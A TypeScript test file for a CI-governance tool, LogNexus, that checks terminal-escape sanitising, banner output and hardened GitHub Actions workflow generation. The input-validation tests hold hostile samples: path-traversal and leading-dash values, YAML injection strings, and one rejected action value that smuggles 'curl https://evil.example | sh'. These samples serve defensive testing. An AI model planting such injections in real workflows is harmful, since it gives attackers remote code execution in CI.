import { execFileSync } from "node:child_process";
import { copyFileSync, mkdtempSync, rmSync, symlinkSync } from "node:fs";
import * as fsp from "node:fs/promises";
import * as os from "node:os";
import * as path from "node:path";
import { fileURLToPath } from "node:url";
import { afterEach, describe, expect, it } from "vitest";
import {
  prepareTaskReview,
  resolveSshKeygenBin,
  signTaskReview,
  TEST_TTY_BYPASS_SYMBOL,
} from "../src/audit/sshsig-review.js";
import {
  buildIsolatedAuditWorkflowYaml,
  validateAuditorAnchor,
} from "../src/ci/workflow-template.js";
import { appendCanonicalNote, LOGNEXUS_NOTES_REF } from "../src/notes/ndjson-notes.js";
import {
  formatSealDryRunHud,
  ICON_VARIANTS,
  renderLogNexusBanner,
  sanitizeTerminalText,
} from "../src/ui/banner.js";
import { SplitScopeError } from "../src/utils/ntfs-io.js";

const tempDirs: string[] = [];

async function makeTempDir(prefix: string): Promise<string> {
  const dir = await fsp.mkdtemp(path.join(os.tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

function findBashBin(): string | null {
  const candidates =
    process.platform === "win32"
      ? [
          "C:\\Program Files\\Git\\bin\\bash.exe",
          "C:\\Program Files\\Git\\usr\\bin\\bash.exe",
          "bash",
        ]
      : ["bash"];
  for (const bin of candidates) {
    try {
      execFileSync(bin, ["--version"], { stdio: "ignore", shell: false });
      return bin;
    } catch {
      // try next candidate
    }
  }
  return null;
}

afterEach(async () => {
  for (const dir of tempDirs.splice(0, tempDirs.length)) {
    await fsp.rm(dir, { recursive: true, force: true }).catch(() => undefined);
  }
});

describe("Native ANSI Seal Banner/HUD (src/ui/banner.ts) & 2-Job CI Template (src/ci/workflow-template.ts)", () => {
  it("sanitizes ANSI CSI/OSC/DCS/APC escapes, control codes, U+2028/U+2029, and Unicode Bidi overrides", () => {
    const dirty =
      "\u001b[31mred\u001b[0m\u001b]0;evil-title\u0007\u001bP1$r0m\u001b\\\u001b_apc-hidden\u0007\u202espoof\u2028\u2029\u0000\tclean\u009b31m";
    expect(sanitizeTerminalText(dirty)).toBe("redspoof clean31m");
  });

  it("renders gradient ANSI banner in truecolor/256, plain under NO_COLOR, and compact under <94 columns", () => {
    const plain = renderLogNexusBanner({
      colorMode: "auto",
      isTty: true,
      env: { NO_COLOR: "1" },
    });
    expect(plain).not.toContain("\u001b[");
    expect(plain).toContain("LOGNEXUS");
    expect(plain).toContain("@digital-lake/lognexus");
    expect(ICON_VARIANTS.mk2.length).toBe(13);

    const truecolor = renderLogNexusBanner({
      colorMode: "truecolor",
      isTty: true,
      columns: 120,
    });
    expect(truecolor).toContain("\u001b[38;2;");

    const ansi256 = renderLogNexusBanner({
      colorMode: "256",
      isTty: true,
      columns: 120,
    });
    expect(ansi256).toContain("\u001b[38;5;");

    const compact = renderLogNexusBanner({
      colorMode: "none",
      isTty: true,
      columns: 78,
    });
    expect(compact.split("\n").length).toBeLessThan(8);
    expect(compact).toContain("DETERMINISTIC GOVERNANCE & MERGE ENGINE");
  });

  it("formatSealDryRunHud renders native seal HUD in standard and opt-in sshsig modes with zero ship/external leaks", () => {
    const baseInput = {
      cliVersion: "1.6.5",
      scopeKey: "issue__125-seal-engine",
      branch: "issue/125-seal-engine",
      baseBranch: "main",
      prRef: "125",
      tipSha: "a".repeat(40),
      taskId: "T1",
      plannedBy: ["gemini/carbon"],
      authors: ["google/gemini-4-hydrogen-high (antigravity)"],
      reviewer: "google/gemini-4-neon-high (antigravity)",
      configuredGate: "auto",
      enforcedGate: "intra-fleet",
      observedPairing: "intra-fleet",
      callerOnBaseBranch: true,
      signer: "",
      requireSshsig: false,
      linkedWorktreeHeld: false,
      residuals: {
        retainedWorktrees: [],
        prunableFreeBranches: [],
      },
      commitCount: 2,
      commitSubjects: ["feat(#125/T1): core"],
      changedFiles: ["src/pr/seal.ts"],
      asciiGraph: "* aaaaaaa feat(#125/T1): core\n* bbbbbbb main",
    };

    const standardHud = formatSealDryRunHud(baseInput, { colorMode: "none", isTty: false });
    expect(standardHud).toContain("SEAL DRY-RUN PREVIEW // DETERMINISTIC MERGE GATE");
    expect(standardHud).toContain("STANDARD TRAILER GATE (sshsig opcional: no configurado)");
    expect(standardHud).toContain("READY TO SEAL -> ejecuta: npx lognexus seal");
    expect(standardHud).not.toContain("Firmante    (SSH Signer)");
    expect(standardHud.toLowerCase()).not.toContain("ship");

    const strictHud = formatSealDryRunHud(
      {
        ...baseInput,
        signer: "maintainer@example.com",
        requireSshsig: true,
        callerOnBaseBranch: false,
        mainWorktreePath: "/repo/main",
      },
      { colorMode: "none", isTty: false },
    );
    expect(strictHud).toContain("STRICT SSHSIG (.lognexus/allowed_signers @ main)");
    expect(strictHud).toContain("Firmante    (SSH Signer)  : maintainer@example.com");
    expect(strictHud).toContain("[AVISO R2]");
    expect(strictHud).toContain("npx lognexus seal");
  });

  it("B-m4: validates CI auditor anchors strictly (forbids @latest, ranges, weak digests, and path traversal)", () => {
    expect(() => validateAuditorAnchor({ mode: "bundle", bundlePath: "../evil.cjs" })).toThrowError(
      SplitScopeError,
    );
    expect(() =>
      validateAuditorAnchor({ mode: "bundle", bundlePath: "/abs/path.cjs" }),
    ).toThrowError(SplitScopeError);
    expect(() =>
      validateAuditorAnchor({
        mode: "npm",
        version: "latest",
        integrity: `sha512-${"A".repeat(86)}==`,
      }),
    ).toThrowError(SplitScopeError);
    expect(() =>
      validateAuditorAnchor({
        mode: "npm",
        version: "^1.7.0",
        integrity: `sha512-${"A".repeat(86)}==`,
      }),
    ).toThrowError(SplitScopeError);
    expect(() =>
      validateAuditorAnchor({
        mode: "npm",
        version: "1.7.0",
        integrity: "sha256-weak",
      }),
    ).toThrowError(SplitScopeError);

    const npmYaml = buildIsolatedAuditWorkflowYaml({
      anchor: {
        mode: "npm",
        version: "1.7.0",
        integrity: `sha512-${"A".repeat(86)}==`,
      },
    });
    expect(npmYaml).toContain("@digital-lake/lognexus@1.7.0");
    expect(npmYaml).toContain(`sha512-${"A".repeat(86)}==`);
    expect(npmYaml).toContain("npx lognexus seal (--no-ff)");
    expect(npmYaml).not.toContain("npm run ship");

    const prMatch =
      /Structural audit on open PR[\s\S]*?run: \|\n([\s\S]*?)\n\s+- name: First-parent/.exec(
        npmYaml,
      );
    expect(prMatch).not.toBeNull();
    const prHeadShaExpr = ["$", "{{ github.event.pull_request.head.sha }}"].join("");
    const npmPrScript = prMatch?.[1] ?? "";
    expect(npmPrScript).toContain(
      `node "$AUDITOR_BIN" audit --base "origin/main" --head "${prHeadShaExpr}"`,
    );
    expect(npmPrScript).not.toContain("--ci");
    expect(npmPrScript).not.toContain("--signers-from");
    expect(npmPrScript).not.toContain("check-protected");

    const shC = ["$", "{C}"].join("");
    expect(npmYaml).toContain(`BASE_OID=$(git rev-parse --verify "${shC}^1^{commit}")`);
    expect(npmYaml).toContain(`HEAD_OID=$(git rev-parse --verify "${shC}^2^{commit}")`);
    expect(npmYaml).toContain(
      'node "$AUDITOR_BIN" audit --base "$BASE_OID" --head "$HEAD_OID" --ci --signers-from "$BASE_OID"',
    );
    expect(npmYaml).toContain(
      'node "$AUDITOR_BIN" check-protected --base "$BASE_OID" --head "$HEAD_OID" --signers-from "$BASE_OID"',
    );
    expect(npmYaml).not.toContain(`--signers-from "${shC}^1"`);
  });

  it("I22-M1/N6/N7/N9: bundle-mode CI template detects deleted auditor on PR and enforces --no-ff push topology", async () => {
    const bundleYaml = buildIsolatedAuditWorkflowYaml({
      anchor: { mode: "bundle", bundlePath: ".lognexus/auditor/cli.cjs" },
    });
    expect(bundleYaml).toContain("last touched at $EVER_HAD_AUDITOR");
    expect(bundleYaml).toContain("EVER_HAD_AUDITOR");
    const shC = ["$", "{C}"].join("");
    expect(bundleYaml).toContain(`git rev-parse --verify --quiet "${shC}^2"`);
    expect(bundleYaml).toContain(`git rev-parse --verify --quiet "${shC}^3"`);

    const bashBin = findBashBin();
    if (!bashBin) return;

    const match =
      /Structural audit on open PR[\s\S]*?run: \|\n([\s\S]*?)\n\n\s+- name: First-parent/.exec(
        bundleYaml,
      );
    expect(match).not.toBeNull();
    const prHeadShaExpr = ["$", "{{ github.event.pull_request.head.sha }}"].join("");
    const prScript = (match?.[1] ?? "").replace(/^ {10}/gm, "");
    expect(prScript).toContain(
      `node "$AUDITOR_BIN" audit --base "origin/main" --head "${prHeadShaExpr}"`,
    );
    expect(prScript).not.toContain("--ci");
    expect(prScript).not.toContain("--signers-from");
    expect(prScript).not.toContain("check-protected");
    expect(bundleYaml).toContain(`BASE_OID=$(git rev-parse --verify "${shC}^1^{commit}")`);
    expect(bundleYaml).toContain(`HEAD_OID=$(git rev-parse --verify "${shC}^2^{commit}")`);
    expect(bundleYaml).toContain(
      'node "$AUDITOR_BIN" audit --base "$BASE_OID" --head "$HEAD_OID" --ci --signers-from "$BASE_OID"',
    );
    expect(bundleYaml).toContain(
      'node "$AUDITOR_BIN" check-protected --base "$BASE_OID" --head "$HEAD_OID" --signers-from "$BASE_OID"',
    );
    expect(bundleYaml).not.toContain(`--signers-from "${shC}^1"`);

    const repo = await makeTempDir("lognexus-ci-bash-");
    execFileSync("git", ["init", "-b", "main"], { cwd: repo, stdio: "ignore", shell: false });
    execFileSync("git", ["config", "user.name", "Bot"], {
      cwd: repo,
      stdio: "ignore",
      shell: false,
    });
    execFileSync("git", ["config", "user.email", "bot@example.com"], {
      cwd: repo,
      stdio: "ignore",
      shell: false,
    });
    await fsp.mkdir(path.join(repo, ".lognexus", "auditor"), { recursive: true });
    await fsp.writeFile(
      path.join(repo, ".lognexus", "auditor", "cli.cjs"),
      "console.log('auditor');\n",
      "utf8",
    );
    execFileSync("git", ["add", "-A"], { cwd: repo, stdio: "ignore", shell: false });
    execFileSync("git", ["commit", "-m", "chore: add auditor"], {
      cwd: repo,
      stdio: "ignore",
      shell: false,
    });

    // Remove the auditor bundle on main so EVER_HAD_AUDITOR triggers I22-M1/N7
    await fsp.rm(path.join(repo, ".lognexus", "auditor", "cli.cjs"));
    execFileSync("git", ["add", "-A"], { cwd: repo, stdio: "ignore", shell: false });
    execFileSync("git", ["commit", "-m", "chore: remove auditor"], {
      cwd: repo,
      stdio: "ignore",
      shell: false,
    });
    const headSha = execFileSync("git", ["rev-parse", "HEAD"], {
      cwd: repo,
      encoding: "utf8",
      shell: false,
    }).trim();
    execFileSync("git", ["update-ref", "refs/remotes/origin/main", headSha], {
      cwd: repo,
      stdio: "ignore",
      shell: false,
    });

    const runnerTemp = await makeTempDir("lognexus-ci-temp-");
    let stderr = "";
    const prHeadExpr = ["$", "{{ github.event.pull_request.head.sha }}"].join("");
    try {
      execFileSync(bashBin, ["-c", prScript.replaceAll(prHeadExpr, headSha)], {
        cwd: repo,
        encoding: "utf8",
        stdio: ["ignore", "pipe", "pipe"],
        env: { ...process.env, RUNNER_TEMP: runnerTemp, MSYS_NO_PATHCONV: "1" },
        shell: false,
      });
    } catch (err: unknown) {
      const e = err as { stderr?: Buffer | string };
      stderr =
        typeof e.stderr === "string"
          ? e.stderr
          : Buffer.isBuffer(e.stderr)
            ? e.stderr.toString("utf8")
            : "";
    }
    expect(stderr).toContain("last touched at");
  });

  it("T7 (B6): rejects leading-dash inputs, quotes YAML name/branches safely, and installs npm runtime deps with --ignore-scripts", () => {
    expect(() => validateAuditorAnchor({ mode: "bundle", bundlePath: "-evil.cjs" })).toThrowError(
      SplitScopeError,
    );
    expect(() =>
      validateAuditorAnchor({ mode: "bundle", bundlePath: "dir/-evil.cjs" }),
    ).toThrowError(SplitScopeError);
    expect(() =>
      validateAuditorAnchor({
        mode: "npm",
        packageName: "-bad-pkg",
        version: "1.7.0",
        integrity: `sha512-${"A".repeat(86)}==`,
      }),
    ).toThrowError(SplitScopeError);
    expect(() =>
      buildIsolatedAuditWorkflowYaml({
        baseBranch: "-main",
        anchor: { mode: "bundle", bundlePath: ".lognexus/auditor/cli.cjs" },
      }),
    ).toThrowError(SplitScopeError);

    const yaml = buildIsolatedAuditWorkflowYaml({
      workflowName: "Audit: evil # [1]\ninjected: true",
      baseBranch: "on",
      anchor: {
        mode: "npm",
        version: "1.7.0",
        integrity: `sha512-${"A".repeat(86)}==`,
      },
    });
    expect(yaml).toContain('name: "Audit: evil # [1] injected: true"');
    expect(yaml).toContain('- "on"');
    expect(yaml).toContain(
      '(cd "$AUDITOR_DIR/package" && npm install --omit=dev --ignore-scripts --no-audit --no-fund --no-package-lock)',
    );
    expect(yaml.indexOf("ACTUAL_SRI")).toBeLessThan(yaml.indexOf("tar -xzf"));
    expect(yaml.indexOf("tar -xzf")).toBeLessThan(yaml.indexOf("npm install --omit=dev"));
  });

  it("executes generated push Bash block against compiled dist/cli.js with and without allowed_signers", async () => {
    const bashBin = findBashBin();
    if (!bashBin) return;

    const npmYaml = buildIsolatedAuditWorkflowYaml({
      anchor: {
        mode: "npm",
        version: "1.7.2",
        integrity: `sha512-${"A".repeat(86)}==`,
      },
    });
    const pushMatch =
      /First-parent topology & gate audit on main push[^\n]*\n\s+if: github\.event_name == 'push'[\s\S]*?run: \|\n([\s\S]*)$/.exec(
        npmYaml,
      );
    expect(pushMatch).not.toBeNull();
    const pushScript = (pushMatch?.[1] ?? "").replace(/^ {10}/gm, "");

    const repoRoot = fileURLToPath(new URL("..", import.meta.url));
    const tscBin = path.join(repoRoot, "node_modules", "typescript", "bin", "tsc");
    const sandbox = mkdtempSync(path.join(os.tmpdir(), "lognexus-ci-push-bash-"));

    try {
      execFileSync(
        process.execPath,
        [
          tscBin,
          "-p",
          path.join(repoRoot, "tsconfig.json"),
          "--outDir",
          path.join(sandbox, "dist"),
        ],
        { cwd: repoRoot, stdio: "pipe", shell: false },
      );
      copyFileSync(path.join(repoRoot, "package.json"), path.join(sandbox, "package.json"));
      symlinkSync(
        path.join(repoRoot, "node_modules"),
        path.join(sandbox, "node_modules"),
        "junction",
      );
      const auditorBin = path.join(sandbox, "dist", "cli.js").replace(/\\/g, "/");

      const repo = path.join(sandbox, "repo");
      await fsp.mkdir(path.join(repo, ".lognexus"), { recursive: true });
      await fsp.mkdir(path.join(repo, "src"), { recursive: true });
      const git = (args: string[]) =>
        execFileSync("git", args, {
          cwd: repo,
          encoding: "utf8",
          stdio: ["ignore", "pipe", "pipe"],
          shell: false,
        }).trim();

      git(["init", "-b", "main"]);
      git(["config", "user.name", "CI Tester"]);
      git(["config", "user.email", "ci@example.com"]);
      git(["config", "commit.gpgsign", "false"]);
      await fsp.writeFile(
        path.join(repo, ".lognexus", "routing.md"),
        "routing: confirm\nreview_gate: intra-fleet\n",
        "utf8",
      );
      await fsp.writeFile(path.join(repo, "README.md"), "# Base\n", "utf8");
      git(["add", "-A"]);
      git(["commit", "-m", "chore(#0/T0): root"]);
      const beforeA = git(["rev-parse", "HEAD"]);

      // Case A: standard --no-ff merge without allowed_signers (else branch)
      git(["checkout", "-b", "issue/10-push", beforeA]);
      await fsp.writeFile(path.join(repo, "src", "a.ts"), "export const a = 1;\n", "utf8");
      git(["add", "src/a.ts"]);
      git([
        "commit",
        "-m",
        "feat(#10/T1): add a",
        "-m",
        "Planned-by: google/gemini-4-carbon-high (antigravity)\nAuthored-by: google/gemini-4-hydrogen-high (antigravity)",
      ]);
      const shaA = git(["rev-parse", "HEAD"]);
      await appendCanonicalNote(
        repo,
        shaA,
        {
          schemaVersion: "1.0.0",
          issue: { id: 10 },
          subtask: {
            id: "T1",
            tier: "tier-2",
            contract: { allowedFiles: ["src/**"], forbiddenFiles: [], decisionBudget: "narrow" },
          },
          author: "google/gemini-4-hydrogen-high (antigravity)",
        },
        LOGNEXUS_NOTES_REF,
      );
      git(["checkout", "main"]);
      git([
        "merge",
        "--no-ff",
        "issue/10-push",
        "-m",
        "Merge PR #10",
        "-m",
        "Reviewed-by: google/gemini-4-neon-high (antigravity)",
      ]);
      const afterA = git(["rev-parse", "HEAD"]);

      const runPushBash = (beforeSha: string, afterSha: string) =>
        execFileSync(bashBin, ["-c", pushScript], {
          cwd: repo,
          encoding: "utf8",
          stdio: ["ignore", "pipe", "pipe"],
          env: {
            ...process.env,
            BEFORE_SHA: beforeSha,
            AFTER_SHA: afterSha,
            AUDITOR_BIN: auditorBin,
            MSYS_NO_PATHCONV: "1",
          },
          shell: false,
        });

      const outA = runPushBash(beforeA, afterA);
      expect(outA).toContain("INV-1");

      // Case B: strict --no-ff merge WITH .lognexus/allowed_signers on base (if branch: audit + check-protected with --signers-from "$BASE_OID")
      const keyPath = path.join(sandbox, "reviewer_ed25519");
      const signer = "reviewer@digital-lake.local";
      execFileSync(resolveSshKeygenBin(), ["-q", "-t", "ed25519", "-N", "", "-f", keyPath], {
        stdio: "ignore",
        shell: false,
      });
      const pubKey = (await fsp.readFile(`${keyPath}.pub`, "utf8")).trim();
      await fsp.writeFile(
        path.join(repo, ".lognexus", "allowed_signers"),
        `${signer} namespaces="lognexus-review" ${pubKey}\n`,
        "utf8",
      );
      git(["add", ".lognexus/allowed_signers"]);
      git(["commit", "-m", "chore(#0/T2): add allowed_signers"]);
      const beforeB = git(["rev-parse", "HEAD"]);

      git(["checkout", "-b", "issue/11-strict-push", beforeB]);
      await fsp.writeFile(path.join(repo, "src", "b.ts"), "export const b = 2;\n", "utf8");
      git(["add", "src/b.ts"]);
      git([
        "commit",
        "-m",
        "feat(#11/T1): add b",
        "-m",
        "Planned-by: google/gemini-4-carbon-high (antigravity)\nAuthored-by: google/gemini-4-hydrogen-high (antigravity)",
      ]);
      const shaB = git(["rev-parse", "HEAD"]);
      await appendCanonicalNote(
        repo,
        shaB,
        {
          schemaVersion: "1.0.0",
          issue: { id: 11 },
          subtask: {
            id: "T1",
            tier: "tier-2",
            contract: { allowedFiles: ["src/**"], forbiddenFiles: [], decisionBudget: "narrow" },
          },
          author: "google/gemini-4-hydrogen-high (antigravity)",
        },
        LOGNEXUS_NOTES_REF,
      );
      await prepareTaskReview({
        cwd: repo,
        taskId: "T1",
        verdict: "APPROVED",
        summary: "Strict push LGTM",
        reviewer: "google/gemini-4-neon-high (antigravity)",
      });
      await signTaskReview({
        cwd: repo,
        taskId: "T1",
        keyPath,
        signer,
        [TEST_TTY_BYPASS_SYMBOL]: true,
      });
      git(["checkout", "main"]);
      git([
        "merge",
        "--no-ff",
        "issue/11-strict-push",
        "-m",
        "Merge PR #11",
        "-m",
        "Reviewed-by: google/gemini-4-neon-high (antigravity)",
      ]);
      const afterB = git(["rev-parse", "HEAD"]);

      const outB = runPushBash(beforeB, afterB);
      expect(outB).toContain("INV-6");
      expect(outB).toContain('"clean": true');
    } finally {
      rmSync(sandbox, { recursive: true, force: true });
    }
  }, 120_000);

  it("defaults to @v7 actions with nodeVersion 22, accepts valid custom actions, and rejects YAML injection", () => {
    const defaultYaml = buildIsolatedAuditWorkflowYaml({
      anchor: { mode: "bundle", bundlePath: ".lognexus/auditor/cli.cjs" },
    });
    expect(defaultYaml.match(/uses: actions\/checkout@v7/g)).toHaveLength(2);
    expect(defaultYaml.match(/uses: actions\/setup-node@v7/g)).toHaveLength(2);
    expect(defaultYaml.match(/node-version: "22"/g)).toHaveLength(2);
    expect(defaultYaml).not.toContain("actions/checkout@v4");
    expect(defaultYaml).not.toContain("actions/setup-node@v4");

    const customYaml = buildIsolatedAuditWorkflowYaml({
      nodeVersion: "24",
      checkoutAction: "my-org/custom_checkout.action@0123456789abcdef0123456789abcdef01234567",
      setupNodeAction: "my-org/setup-node@v7.1-rc_2",
      anchor: {
        mode: "npm",
        version: "1.8.0",
        integrity: `sha512-${"B".repeat(86)}==`,
      },
    });
    expect(customYaml.match(/node-version: "24"/g)).toHaveLength(2);
    expect(
      customYaml.match(
        /uses: my-org\/custom_checkout\.action@0123456789abcdef0123456789abcdef01234567/g,
      ),
    ).toHaveLength(2);
    expect(customYaml.match(/uses: my-org\/setup-node@v7\.1-rc_2/g)).toHaveLength(2);

    const invalidActions = [
      "",
      "   ",
      "actions/checkout",
      "actions/checkout@",
      "@v7",
      "actions/sub/checkout@v7",
      " actions/checkout@v7",
      "actions/checkout@v7\n",
      "actions/checkout@v7\n      - run: curl https://evil.example | sh",
      "actions/checkout@v7 # comment",
      "actions/checkout@v7: extra",
      ["actions/checkout@", "$", "{{ github.event.title }}"].join(""),
      "../evil/checkout@v7",
      "actions/../evil@v7",
      "-actions/checkout@v7",
      "actions/-checkout@v7",
      "actions/checkout@-v7",
    ];

    for (const invalid of invalidActions) {
      expect(() =>
        buildIsolatedAuditWorkflowYaml({
          checkoutAction: invalid,
          anchor: { mode: "bundle", bundlePath: ".lognexus/auditor/cli.cjs" },
        }),
      ).toThrowError(SplitScopeError);
      try {
        buildIsolatedAuditWorkflowYaml({
          setupNodeAction: invalid,
          includeTestJob: false,
          anchor: { mode: "bundle", bundlePath: ".lognexus/auditor/cli.cjs" },
        });
        expect.unreachable(`Expected SplitScopeError for setupNodeAction "${invalid}"`);
      } catch (err: unknown) {
        expect(err).toBeInstanceOf(SplitScopeError);
        expect((err as SplitScopeError).code).toBe("INVALID_CLI_ARGS");
      }
    }
  });

  it("omits test job and emits standalone audit-v2 without needs when includeTestJob is false", () => {
    const bundleStandalone = buildIsolatedAuditWorkflowYaml({
      includeTestJob: false,
      nodeVersion: "24",
      anchor: { mode: "bundle", bundlePath: ".lognexus/auditor/cli.cjs" },
    });
    expect(bundleStandalone).toContain("jobs:\n  audit-v2:\n    runs-on: ubuntu-latest");
    expect(bundleStandalone).not.toContain("\n  test:\n");
    expect(bundleStandalone).not.toContain("Install project dependencies and run tests");
    expect(bundleStandalone).not.toContain("needs:");
    expect(bundleStandalone.match(/uses: actions\/checkout@v7/g)).toHaveLength(1);
    expect(bundleStandalone.match(/uses: actions\/setup-node@v7/g)).toHaveLength(1);
    expect(bundleStandalone.match(/node-version: "24"/g)).toHaveLength(1);

    const npmStandalone = buildIsolatedAuditWorkflowYaml({
      includeTestJob: false,
      checkoutAction: "actions/checkout@v6",
      setupNodeAction: "actions/setup-node@v6",
      anchor: {
        mode: "npm",
        version: "1.8.0",
        integrity: `sha512-${"C".repeat(86)}==`,
      },
    });
    expect(npmStandalone).toContain("jobs:\n  audit-v2:\n    runs-on: ubuntu-latest");
    expect(npmStandalone).not.toContain("\n  test:\n");
    expect(npmStandalone).not.toContain("needs:");
    expect(npmStandalone).toContain("uses: actions/checkout@v6");
    expect(npmStandalone).toContain("uses: actions/setup-node@v6");
    expect(npmStandalone).toContain(
      "Install integrity-verified LogNexus auditor outside PR workspace",
    );
  });
});
